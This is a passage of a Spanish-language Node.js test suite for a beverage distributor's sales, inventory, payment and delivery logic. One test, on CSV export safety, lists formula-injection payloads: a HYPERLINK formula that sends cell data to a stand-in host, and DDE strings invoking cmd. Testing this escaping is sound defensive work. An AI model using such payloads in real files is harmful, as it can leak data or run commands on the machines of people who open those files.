/* =====================================================================
   pruebas/prueba_logica.js — Lógica de negocio (Node puro, sin instalar nada)
   Uso: node pruebas/prueba_logica.js
   Carga js/02-util.js, js/00-datos-semilla.js y js/01-almacen.js en un
   contexto aislado (sin IndexedDB ni localStorage → motor "memoria").
   ===================================================================== */
"use strict";
var fs = require("fs"),
  path = require("path"),
  vm = require("vm");
var RAIZ = path.join(__dirname, "..");

var ok = 0,
  mal = 0,
  cola = [];
function prueba(nombre, fn) {
  cola.push([nombre, fn]);
}
function igual(a, b, m) {
  if (JSON.stringify(a) !== JSON.stringify(b))
    throw new Error((m || "") + " esperado " + JSON.stringify(b) + ", obtenido " + JSON.stringify(a));
}
function cierto(c, m) {
  if (!c) throw new Error(m || "condición falsa");
}
function lanza(fn, texto) {
  try {
    fn();
  } catch (e) {
    if (texto && e.message.indexOf(texto) < 0) throw new Error("error distinto: " + e.message);
    return;
  }
  throw new Error("no lanzó error");
}

/** Crea un "navegador" nuevo con los scripts cargados. semillaMod(semilla) permite cambiar la semilla. */
function nuevoContexto(semillaMod, almacen) {
  var ctx = {
    console: console,
    setTimeout: setTimeout,
    clearTimeout: clearTimeout,
    Promise: Promise,
    Date: Date,
    Math: Math,
    JSON: JSON,
  };
  if (almacen)
    ctx.localStorage = {
      // localStorage falso que sobrevive entre "aperturas" de la app
      getItem: function (k) {
        return Object.prototype.hasOwnProperty.call(almacen, k) ? almacen[k] : null;
      },
      setItem: function (k, v) {
        almacen[k] = String(v);
      },
      removeItem: function (k) {
        delete almacen[k];
      },
    };
  ctx.window = ctx;
  ctx.LP_SIN_ASISTENTE = true;
  vm.createContext(ctx);
  require("./ayuda_i18n").preparar(ctx);
  ["public/js/02-util.js", "../privado/la-popular/00-datos-semilla.js"].forEach(function (f) {
    vm.runInContext(fs.readFileSync(path.join(RAIZ, f), "utf8"), ctx, { filename: f });
  });
  if (semillaMod) semillaMod(ctx.LP.semilla);
  vm.runInContext(fs.readFileSync(path.join(RAIZ, "public/js/01-almacen.js"), "utf8"), ctx, {
    filename: "01-almacen.js",
  });
  return ctx.LP;
}
/** Primera variante con precio cuyo producto se llama así. */
function varDe(LP, nombre) {
  var p = LP.datos.productos().filter(function (x) {
    return x.nombre === nombre;
  })[0];
  var v = p.variantes.filter(function (x) {
    return !x.sinPrecio && x.precio > 0;
  })[0];
  return { p: p, v: v };
}
function linea(LP, x, cajas, precio) {
  return {
    productoId: x.p.id,
    varianteId: x.v.id,
    descripcion: LP.datos.descripcion(x.p, x.v),
    cajas: cajas,
    precio: precio !== undefined ? precio : x.v.precio,
    unidades: x.v.unidades,
    oz: x.v.oz,
    aplicaSodaTax: x.p.aplicaSodaTax,
  };
}

/* ---------------- Utilidades ---------------- */
prueba("dinero() formatea centavos en USD", function () {
  var LP = nuevoContexto(),
    U = LP.util;
  igual(U.dinero(123456), "$1,234.56");
  igual(U.dinero(5), "$0.05");
  igual(U.dinero(-100), "-$1.00");
  igual(U.dinero(123456789), "$1,234,567.89");
});
prueba("aCentavos() sin errores de coma flotante", function () {
  var U = nuevoContexto().util;
  igual(U.aCentavos("1.005"), 101);
  igual(U.aCentavos("$1,234.5"), 123450);
  igual(U.aCentavos("0.1"), 10);
  igual(U.aCentavos(".29"), 29);
  igual(U.aCentavos("16.19"), 1619);
  igual(U.aCentavos("abc"), null);
  igual(U.aCentavos(""), null);
  igual(U.aCentavos("-3.25"), -325);
  // 0.1 + 0.2 en centavos da exacto
  igual(U.aCentavos("0.1") + U.aCentavos("0.2"), 30);
});
prueba(
  "proximoDiaHabil(): Monday to Sunday by default (Matías, Nov 27 2026: each company turns off the days it does not deliver)",
  function () {
    var U = nuevoContexto().util;
    igual(U.proximoDiaHabil("2026-11-12"), "2026-11-13"); // jueves → viernes
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14"); // viernes → sábado
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15"); // Saturday → Sunday (delivered by default too)
    igual(U.proximoDiaHabil("2026-11-15"), "2026-11-16"); // domingo → lunes
    igual(U.diaSemana("2026-11-16"), 1);
    igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  }
);
prueba("proximoDiaHabil(): días de reparto configurables y salvaguarda", function () {
  var U = nuevoContexto().util;
  U.setDiasReparto([1, 2, 3, 4, 5]); // solo lunes a viernes
  igual(U.proximoDiaHabil("2026-11-13"), "2026-11-16"); // viernes → lunes
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-16");
  cierto(!U.esDiaReparto("2026-11-14"));
  cierto(U.esDiaReparto("2026-11-13"));
  U.setDiasReparto([7, 3, 3, "6", 9, 0]); // desordenada, repetida y con basura → [3,6,7]
  igual(JSON.stringify(U.diasReparto()), "[3,6,7]");
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15"); // sábado → domingo
  igual(U.proximoDiaHabil("2026-11-15"), "2026-11-18"); // domingo → miércoles
  igual(U.proximoDiaHabil("2026-11-12", [1]), "2026-11-16"); // lista explícita: solo lunes
  U.setDiasReparto([]); // empty → Monday to Sunday (never hangs)
  igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14");
  igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
  U.setDiasReparto(null);
  igual(JSON.stringify(U.diasReparto()), "[1,2,3,4,5,6,7]");
  igual(U.proximoDiaHabil("2026-11-14", []), "2026-11-15");
});
prueba("formatoTelefono() y búsqueda sin acentos", function () {
  var U = nuevoContexto().util;
  igual(U.formatoTelefono("(215) 555 0142"), "215-555-0142");
  igual(U.formatoTelefono("+1 215 555 0142"), "215 555 0142");
  cierto(U.coincide("Público en general", "publico GENERAL"));
  cierto(!U.coincide("Arabe", "pizza"));
});
prueba("CSV: escribir y leer con comas, comillas y saltos", function () {
  var U = nuevoContexto().util;
  var filas = [
    ["Nombre", "Dirección"],
    ['Pizza "Sol", Inc', "100 Calle Ejemplo\nPiso 2"],
    ["Á", ""],
  ];
  var txt = U.escribirCSV(filas);
  igual(U.leerCSV(txt), filas);
  igual(U.leerCSV("a;b\n1;2"), [
    ["a", "b"],
    ["1", "2"],
  ]);
});

prueba("CSV: una celda que empieza con = + - @ no se ejecuta como fórmula (seguridad, 23 nov)", function () {
  var U = nuevoContexto().util;
  function celda(v) {
    return U.leerCSV(U.escribirCSV([["x"], [v]]))[1][0];
  }
  igual(celda('=HYPERLINK("http://x.example/?"&A1,"clic")'), '\'=HYPERLINK("http://x.example/?"&A1,"clic")');
  igual(celda("+cmd|' /C calc'!A0"), "'+cmd|' /C calc'!A0");
  igual(celda("-2+3+cmd|' /C calc'!A0"), "'-2+3+cmd|' /C calc'!A0");
  igual(celda("@SUM(1+1)*cmd|' /C calc'!A0"), "'@SUM(1+1)*cmd|' /C calc'!A0");
  igual(celda("\t=1+1"), "'\t=1+1");
  // lo normal no cambia: números, negativos, teléfonos con +, texto con = en medio
  igual(celda("-5"), "-5");
  igual(celda("-12.50"), "-12.50");
  igual(celda("+1 215 555 0142"), "+1 215 555 0142");
  igual(celda("(215) 555-0142"), "(215) 555-0142");
  igual(celda("Pizza = rica"), "Pizza = rica");
  igual(celda("Café -Sol"), "Café -Sol");
  igual(celda(1234), "1234");
  igual(celda(-3), "-3");
  igual(U.escribirCSV([[null, "a"]]).replace("\ufeff", ""), ",a");
});

/* ---------------- Cálculo de venta ---------------- */
prueba("calcularVenta(): subtotal, descuento %, IVA y Soda Tax en centavos", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var cfg = JSON.parse(JSON.stringify(D.config()));
    var v = {
      lineas: [
        { cajas: 3, precio: 1619, oz: 12, unidades: 24, aplicaSodaTax: true },
        { cajas: 2, precio: 2039, oz: null, unidades: null, aplicaSodaTax: false },
      ],
      otrosCargos: 500,
      descuentoModo: "%",
      descuentoValor: 10,
    };
    var t = D.calcularVenta(v, cfg);
    igual(t.subtotal, 3 * 1619 + 2 * 2039);
    igual(t.descuento, Math.round(8935 * 0.1));
    igual(t.iva, 0);
    igual(t.sodaTax, 0);
    igual(t.total, 8935 + 500 - 894);
    igual(t.cajas, 5);
    cfg.impuestos.ivaActivo = true;
    cfg.impuestos.sodaActivo = true;
    t = D.calcularVenta(v, cfg);
    igual(t.sodaTax, Math.round(12 * 24 * 3 * 1.5), "soda"); // 1296 = $12.96
    igual(t.iva, Math.round(((8935 + 500 - 894) * 8) / 100), "iva");
    igual(t.total, 8935 + 500 - 894 + t.iva + 1296);
    cierto(Number.isInteger(t.total), "total entero");
  });
});

prueba("config.diasReparto: Monday to Sunday by default, saved, and drives the dates", function () {
  var LP = nuevoContexto(),
    D = LP.datos,
    U = LP.util;
  return D.iniciar().then(function () {
    igual(JSON.stringify(D.config().diasReparto), "[1,2,3,4,5,6,7]", "empresa nueva / config existente sin el campo");
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-14");
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
    var c = JSON.parse(JSON.stringify(D.config()));
    c.diasReparto = [1, 2, 3, 4, 5];
    D.guardarConfig(c);
    igual(U.proximoDiaHabil("2026-11-13"), "2026-11-16");
    c.diasReparto = []; // lista vacía: salvaguarda
    D.guardarConfig(c);
    igual(JSON.stringify(D.config().diasReparto), "[1,2,3,4,5,6,7]");
    c.diasReparto = [1, 7];
    c.diasPorZona = { Norte: [1, 7] };
    c.zonas = ["Norte"];
    D.guardarConfig(c);
    igual(U.proximoDiaHabil("2026-11-14"), "2026-11-15");
    cierto(D.zonaSaleEseDia("Norte", "2026-11-15"), "la zona sale el domingo");
    cierto(!D.zonaSaleEseDia("Norte", "2026-11-14"), "y no el sábado");
  });
});

/* ---------------- Numeración, inventario, pagos ---------------- */
prueba("Venta: ticket 25370 → 25371, invoice, inventario y pago parcial", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola"),
      takis = varDe(LP, "Takis");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 50 }], "Sun Wholesale, carrito #1");
    igual(coca.v.existencias, 50);
    // (cambio de diseño) solo avisa negativo si la variante ya tuvo inventario cargado: se carga 1 caja de Takis
    D.recibirMercancia([{ varianteId: takis.v.id, cajas: 1 }], "");
    var r1 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 10), linea(LP, takis, 3)] },
      { metodo: "Efectivo", recibido: 10000 }
    );
    igual(r1.venta.ticket, 25370);
    igual(r1.venta.invoice, "INV-" + new Date().getFullYear() + "-25370");
    igual(coca.v.existencias, 40);
    igual(takis.v.existencias, -2);
    cierto(r1.avisos.length === 1 && /negativo/.test(r1.avisos[0]), "aviso de negativo");
    igual(r1.pago.monto, 10000);
    igual(r1.pago.recibo, "REC-01001");
    igual(D.saldoVenta(r1.venta), r1.venta.total - 10000);
    igual(D.estadoPago(r1.venta), "Parcial");
    var r2 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1001", lineas: [linea(LP, coca, 1)] },
      { metodo: "Crédito", recibido: 0 }
    );
    igual(r2.venta.ticket, 25371);
    igual(r2.pago, null);
    igual(D.estadoPago(r2.venta), "Pendiente");
    igual(D.config().numeracion.proximoTicket, 25372);
  });
});
prueba("Efectivo de más: pago = total, guarda recibido y cambio", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 1, 1619)] },
      { metodo: "Efectivo", recibido: 2000 }
    );
    igual(r.pago.monto, 1619);
    igual(r.pago.recibido, 2000);
    igual(r.pago.cambio, 381);
    igual(D.estadoPago(r.venta), "Pagado");
  });
});
prueba("Cotización: COT-0001, sin ticket, sin inventario ni saldo", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var r = D.registrarVenta({ tipo: "cotizacion", clienteId: "CL-1000", lineas: [linea(LP, coca, 5)] }, null);
    igual(r.venta.ticket, null);
    igual(r.venta.cotizacion, "COT-0001");
    igual(coca.v.existencias, 0);
    igual(D.saldoCliente("CL-1000"), 0);
    igual(D.config().numeracion.proximoTicket, 25370);
    var v = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 5)], deCotizacionId: r.venta.id },
      { metodo: "Crédito" }
    );
    igual(v.venta.ticket, 25370);
    igual(D.venta(r.venta.id).convertidaA, v.venta.id);
  });
});
prueba("Anular: devuelve inventario, el número no se reutiliza", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 20 }], "");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 8)] },
      { metodo: "Crédito" }
    );
    igual(coca.v.existencias, 12);
    D.anularVenta(r.venta.id, "prueba");
    igual(coca.v.existencias, 20);
    igual(D.saldoVenta(D.venta(r.venta.id)), 0);
    igual(D.saldoCliente("CL-1000"), 0);
    var r2 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 1)] },
      { metodo: "Crédito" }
    );
    igual(r2.venta.ticket, 25371, "no reutiliza 25370");
    // Aunque alguien baje el próximo ticket, nunca se repite
    D.config().numeracion.proximoTicket = 100;
    var r3 = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 1)] },
      { metodo: "Crédito" }
    );
    igual(r3.venta.ticket, 25372);
  });
});
prueba("Pagos: se aplican a los tickets más viejos primero; no excede sin 'a favor'", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var a = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1002", lineas: [linea(LP, coca, 1, 10000)] },
      { metodo: "Crédito" }
    ).venta;
    a.fecha = "2026-01-01T12:00:00.000Z";
    var b = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1002", lineas: [linea(LP, coca, 1, 5000)] },
      { metodo: "Crédito" }
    ).venta;
    igual(D.saldoCliente("CL-1002"), 15000);
    var dist = D.distribuirPago("CL-1002", 12000);
    igual(
      dist.aplicaciones.map(function (x) {
        return [x.ticket, x.monto];
      }),
      [
        [a.ticket, 10000],
        [b.ticket, 2000],
      ]
    );
    lanza(function () {
      D.registrarPago({ clienteId: "CL-1002", monto: 20000, metodo: "Cheque" });
    }, "a favor");
    var p = D.registrarPago({ clienteId: "CL-1002", monto: 12000, metodo: "Cheque", referencia: "1234" });
    igual(p.recibo, "REC-01001");
    igual(p.saldoAnterior, 15000);
    igual(p.saldoPosterior, 3000);
    igual(D.estadoPago(a), "Pagado");
    igual(D.saldoVenta(b), 3000);
    var p2 = D.registrarPago({ clienteId: "CL-1002", monto: 5000, metodo: "Zelle", aFavor: true });
    igual(D.saldoCliente("CL-1002"), -2000, "2000 a favor");
    D.anularPago(p2.id);
    igual(D.saldoCliente("CL-1002"), 3000);
    D.anularPago(p.id);
    igual(D.saldoCliente("CL-1002"), 15000);
  });
});
prueba("Edición de venta: mantiene número, corrige inventario", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 30 }], "");
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 10)] },
      { metodo: "Crédito" }
    );
    cierto(D.sePuedeEditar(r.venta));
    var e = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 4)], editandoId: r.venta.id },
      { metodo: "Crédito" }
    );
    igual(e.venta.ticket, r.venta.ticket);
    igual(coca.v.existencias, 26);
    igual(D.ventas().length, 1);
    D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    cierto(!D.sePuedeEditar(D.venta(r.venta.id)), "con pagos ya no se edita");
  });
});
prueba("Ajuste por conteo fija la existencia y guarda la diferencia; faltantes", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia([{ varianteId: coca.v.id, cajas: 10 }], "");
    var m = D.ajustarExistencia(coca.v.id, 7, "conteo");
    igual(m.cajas, -3);
    igual(coca.v.existencias, 7);
    coca.v.minimo = 12;
    cierto(
      D.faltantes().some(function (x) {
        return x.variante.id === coca.v.id && x.falta === 5;
      })
    );
    D.devolucion(coca.v.id, 2, "cliente");
    igual(coca.v.existencias, 9);
  });
});
prueba("Entregas: camión sugerido, orden de paradas, zona que no sale", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    cierto(!D.zonaSaleEseDia("New Jersey", "2026-11-16"), "NJ no sale lunes");
    cierto(D.zonaSaleEseDia("New Jersey", "2026-11-17"), "NJ sale martes");
    igual(D.proximoRepartoZona("New Jersey", "2026-11-12"), "2026-11-17");
    var f = "2026-11-16";
    var a = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 30)], entrega: { fecha: f, camionId: "CAM-1" } },
      { metodo: "Crédito" }
    ).venta;
    // otro cliente de la misma zona (Norte) → mismo camión sugerido
    igual(D.sugerirCamion(f, "Norte"), "CAM-1");
    var b = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1001", lineas: [linea(LP, coca, 20)], entrega: { fecha: f, camionId: "CAM-1" } },
      { metodo: "Crédito" }
    ).venta;
    igual(
      D.paradas(f, "CAM-1").map(function (v) {
        return v.id;
      }),
      [a.id, b.id]
    );
    D.moverParada(b.id, -1);
    igual(
      D.paradas(f, "CAM-1").map(function (v) {
        return v.id;
      }),
      [b.id, a.id]
    );
    igual(D.cajasCamion("CAM-1", f), 50);
    D.actualizarEntrega(a.id, { estado: "entregado", recibidoPor: "José" });
    cierto(!!D.venta(a.id).entrega.entregadoEn);
    cierto(!D.sePuedeEditar(D.venta(a.id)), "entregada no se edita");
    D.actualizarEntrega(b.id, { camionId: "CAM-2" });
    igual(D.cajasCamion("CAM-1", f), 30);
  });
});

/* ---------------- Respaldo ---------------- */
prueba("Exportar → importar (reemplazar y combinar) conserva todo, incl. 'sugerido'", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 3)] },
      { metodo: "Efectivo", recibido: 1000 }
    );
    var json = JSON.parse(JSON.stringify(D.exportarTodo()));
    var nSug = 0;
    json.datos.productos.forEach(function (p) {
      p.variantes.forEach(function (v) {
        if (v.sugerido) nSug++;
      });
    });
    var LP2 = nuevoContexto(),
      D2 = LP2.datos;
    return D2.iniciar().then(function () {
      D2.importarTodo(json, "reemplazar");
      igual(D2.ventas().length, 1);
      igual(D2.pagos().length, 1);
      igual(D2.saldoCliente("CL-1000"), D.saldoCliente("CL-1000"));
      var nSug2 = 0;
      D2.productos().forEach(function (p) {
        p.variantes.forEach(function (v) {
          if (v.sugerido) nSug2++;
        });
      });
      igual(nSug2, nSug, "sugeridos");
      var r = D2.importarTodo(json, "combinar");
      igual(r.ventas, 0, "combinar no duplica");
      lanza(function () {
        D2.importarTodo({ hola: 1 }, "reemplazar");
      }, "no es un respaldo");
    });
  });
});
prueba("Demo: cargar y borrar deja existencias y numeración como estaban", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var antes = JSON.stringify(D.productos());
    cierto(D.cargarDemo());
    cierto(D.ventas().length === 6 && D.pagos().length === 3, "6 ventas, 3 pagos");
    igual(D.config().numeracion.proximoTicket, 25370);
    D.borrarDemo();
    igual(D.ventas().length, 0);
    igual(JSON.stringify(D.productos()), antes);
  });
});

/* ---------------- Fusión de semilla nueva ---------------- */
prueba("Semilla nueva: agrega lo nuevo sin pisar lo editado ni revivir lo borrado", function () {
  // 1) Instalación con una semilla "vieja" (sin el último producto y sin la última variante de Coca-Cola)
  var guardado = null;
  var LP = nuevoContexto(function (s) {
    s.productos = s.productos.slice(0, -1);
    var c = s.productos.filter(function (p) {
      return p.nombre === "Coca-Cola";
    })[0];
    c.variantes = c.variantes.slice(0, -1);
  });
  var D = LP.datos;
  return D.iniciar().then(function () {
    var coca = D.productos().filter(function (p) {
      return p.nombre === "Coca-Cola";
    })[0];
    coca.variantes[0].precio = 99999; // la persona cambió un precio
    var pepsi = D.productos().filter(function (p) {
      return p.nombre === "Pepsi";
    })[0];
    var borrada = pepsi.variantes.pop().id; // y borró una variante
    D.guardarProducto(pepsi);
    guardado = JSON.parse(
      JSON.stringify({
        config: D.config(),
        clientes: D.clientes(),
        productos: D.productos(),
        meta: { firmaSemilla: "vieja", idsSemilla: null },
      })
    );
    // 2) Se publica la semilla completa: un iPad con esos datos guardados arranca
    var LP2 = nuevoContexto();
    var semCompleta = LP2.semilla;
    var D2 = LP2.datos;
    return D2.iniciar().then(function () {
      // simular "datos guardados" cargándolos y fusionando
      D2.importarTodo(
        {
          datos: {
            config: guardado.config,
            clientes: guardado.clientes,
            productos: guardado.productos,
            ventas: [],
            pagos: [],
            movimientos: [],
          },
        },
        "reemplazar"
      );
      // marcar como vistos los ids de la semilla vieja (lo que tenía el iPad)
      var vistos = [];
      guardado.productos.forEach(function (p) {
        vistos.push(p.id);
        p.variantes.forEach(function (v) {
          vistos.push(v.id);
        });
      });
      vistos.push(borrada);
      LP2.datos.guardarMeta("firmaSemilla", "vieja");
      LP2.datos.guardarMeta("idsSemilla", vistos);
      var r = D2.fusionarSemilla();
      igual(r.productos, 1, "1 producto nuevo");
      igual(
        r.variantes,
        1 + semCompleta.productos[semCompleta.productos.length - 1].variantes.length,
        "variantes nuevas"
      );
      var coca2 = D2.productos().filter(function (p) {
        return p.nombre === "Coca-Cola";
      })[0];
      igual(coca2.variantes[0].precio, 99999, "no pisa precio editado");
      igual(
        coca2.variantes.length,
        semCompleta.productos.filter(function (p) {
          return p.nombre === "Coca-Cola";
        })[0].variantes.length
      );
      var pepsi2 = D2.productos().filter(function (p) {
        return p.nombre === "Pepsi";
      })[0];
      cierto(
        !pepsi2.variantes.some(function (v) {
          return v.id === borrada;
        }),
        "no revive lo borrado"
      );
      igual(D2.fusionarSemilla().variantes, 0, "segunda vez no hace nada");
    });
  });
});

prueba("Persistencia real: datos guardados + semilla nueva al volver a abrir", function () {
  var disco = {};
  var quitado = null;
  var LP = nuevoContexto(function (s) {
    quitado = s.productos.pop().id; // la versión vieja no tenía este producto
    var c = s.productos.filter(function (p) {
      return p.nombre === "Sprite";
    })[0];
    c.variantes = c.variantes.slice(0, 1); // ni las demás variantes de Sprite
  }, disco);
  var D = LP.datos,
    coca;
  return D.iniciar()
    .then(function (motor) {
      igual(motor, "localstorage");
      coca = varDe(LP, "Coca-Cola");
      coca.v.precio = 77777;
      D.guardarProducto(coca.p);
      D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 2)] }, { metodo: "Crédito" });
      return D.guardarAhora();
    })
    .then(function () {
      var LP2 = nuevoContexto(null, disco),
        D2 = LP2.datos; // se abre la app con la semilla nueva
      return D2.iniciar().then(function () {
        igual(D2.ventas().length, 1, "la venta sigue");
        igual(D2.variante(coca.v.id).variante.precio, 77777, "precio editado intacto");
        cierto(!!D2.producto(quitado), "producto nuevo agregado");
        var sprite = D2.productos().filter(function (p) {
          return p.nombre === "Sprite";
        })[0];
        igual(
          sprite.variantes.length,
          LP2.semilla.productos.filter(function (p) {
            return p.nombre === "Sprite";
          })[0].variantes.length,
          "variantes nuevas de Sprite"
        );
        igual(D2.config().numeracion.proximoTicket, 25371, "numeración intacta");
      });
    });
});

/* ---------------- Añadidas por control de calidad ---------------- */
prueba(
  "calcularVenta(): descuento en $, otros cargos, Soda Tax solo en líneas marcadas y con oz×unidades",
  function () {
    var LP = nuevoContexto(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var cfg = JSON.parse(JSON.stringify(D.config()));
      cfg.impuestos.sodaActivo = true;
      cfg.impuestos.ivaActivo = false;
      var v = {
        lineas: [
          { cajas: 2, precio: 2995, oz: 20, unidades: 24, aplicaSodaTax: true }, // 20×24×2×1.5 = 1440
          { cajas: 4, precio: 899, oz: 16.9, unidades: 24, aplicaSodaTax: false }, // agua: sin Soda Tax
          { cajas: 1, precio: 1000, oz: null, unidades: null, aplicaSodaTax: true }, // sin oz: no se puede calcular → 0
        ],
        otrosCargos: 250,
        descuentoModo: "$",
        descuentoValor: 1000,
      };
      var t = D.calcularVenta(v, cfg);
      igual(t.subtotal, 2 * 2995 + 4 * 899 + 1000);
      igual(t.descuento, 1000);
      igual(t.otrosCargos, 250);
      igual(t.sodaTax, 1440);
      igual(t.iva, 0);
      igual(t.total, t.subtotal + 250 - 1000 + 1440);
      igual(t.cajas, 7);
      cfg.impuestos.sodaActivo = false;
      igual(D.calcularVenta(v, cfg).sodaTax, 0, "apagado");
      cfg.impuestos.ivaActivo = true;
      igual(D.calcularVenta(v, cfg).iva, Math.round((t.subtotal + 250 - 1000) * 0.08), "IVA 8 % sobre base");
      // config por defecto: IVA y Soda Tax apagados
      igual(D.config().impuestos.ivaActivo, false);
      igual(D.config().impuestos.sodaActivo, false);
    });
  }
);
prueba("Precio especial por cliente: precioPara() y la venta lo usa", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    var c = D.cliente("CL-1003");
    c.preciosEspeciales = {};
    c.preciosEspeciales[coca.v.id] = 1500;
    D.guardarCliente(c);
    igual(D.precioPara("CL-1003", coca.v.id), { precio: 1500, especial: true });
    igual(D.precioPara("CL-1000", coca.v.id), { precio: coca.v.precio, especial: false });
    var r = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1003", lineas: [linea(LP, coca, 2, D.precioPara("CL-1003", coca.v.id).precio)] },
      { metodo: "Crédito" }
    );
    igual(r.venta.total, 3000);
    igual(D.saldoCliente("CL-1003"), 3000);
  });
});
prueba("Numeración: recibos correlativos y no bajan del último usado", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 5)] }, { metodo: "Crédito" });
    var p1 = D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    D.config().numeracion.proximoRecibo = 1;
    var p2 = D.registrarPago({ clienteId: "CL-1000", monto: 100, metodo: "Efectivo" });
    igual([p1.recibo, p2.recibo], ["REC-01001", "REC-01002"]);
    var tickets = [];
    for (var i = 0; i < 5; i++)
      tickets.push(
        D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 1)] }, { metodo: "Crédito" })
          .venta.ticket
      );
    igual(tickets, [25371, 25372, 25373, 25374, 25375], "correlativos sin saltos");
  });
});
prueba(
  "Estados de pago: Pendiente → Parcial → Pagado; anular pago vuelve atrás; venta anulada no suma saldo",
  function () {
    var LP = nuevoContexto(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var coca = varDe(LP, "Coca-Cola");
      var v = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1004", lineas: [linea(LP, coca, 1, 5000)] },
        { metodo: "Crédito" }
      ).venta;
      igual(D.estadoPago(v), "Pendiente");
      var a = D.registrarPago({ clienteId: "CL-1004", monto: 2000, metodo: "Zelle" });
      igual(D.estadoPago(v), "Parcial");
      igual(D.saldoVenta(v), 3000);
      var b = D.registrarPago({ clienteId: "CL-1004", monto: 3000, metodo: "Cheque", referencia: "77" });
      igual(D.estadoPago(v), "Pagado");
      igual(D.saldoCliente("CL-1004"), 0);
      D.anularPago(b.id, "cheque rebotado");
      igual(D.estadoPago(v), "Parcial");
      igual(D.saldoCliente("CL-1004"), 3000);
      cierto(D.pago(b.id).anulado === true, "el pago queda marcado anulado, no se borra");
      D.anularPago(a.id);
      igual(D.estadoPago(v), "Pendiente");
      var w = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1004", lineas: [linea(LP, coca, 1, 7000)] },
        { metodo: "Crédito" }
      ).venta;
      D.anularVenta(w.id, "error");
      igual(D.saldoCliente("CL-1004"), 5000);
    });
  }
);
prueba("Inventario: entrada suma, venta resta, movimientos registrados con tipo", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var coca = varDe(LP, "Coca-Cola");
    D.recibirMercancia(
      [
        { varianteId: coca.v.id, cajas: 15 },
        { varianteId: coca.v.id, cajas: 5 },
      ],
      "Sun Wholesale, carrito #9"
    );
    igual(coca.v.existencias, 20);
    D.registrarVenta({ tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, coca, 6)] }, { metodo: "Crédito" });
    igual(coca.v.existencias, 14);
    var tipos = D.movimientos()
      .filter(function (m) {
        return m.varianteId === coca.v.id;
      })
      .map(function (m) {
        return m.tipo + ":" + m.cajas;
      });
    igual(tipos, ["entrada:15", "entrada:5", "venta:-6"]);
  });
});

prueba(
  "Inventario sin cargar = neutro (no faltante); 'Controlar inventario' apagado no descuenta ni devuelve",
  function () {
    var LP = nuevoContexto(),
      D = LP.datos;
    return D.iniciar().then(function () {
      var pepsi = varDe(LP, "Pepsi");
      igual(D.estadoStock(pepsi.v), "sincargar");
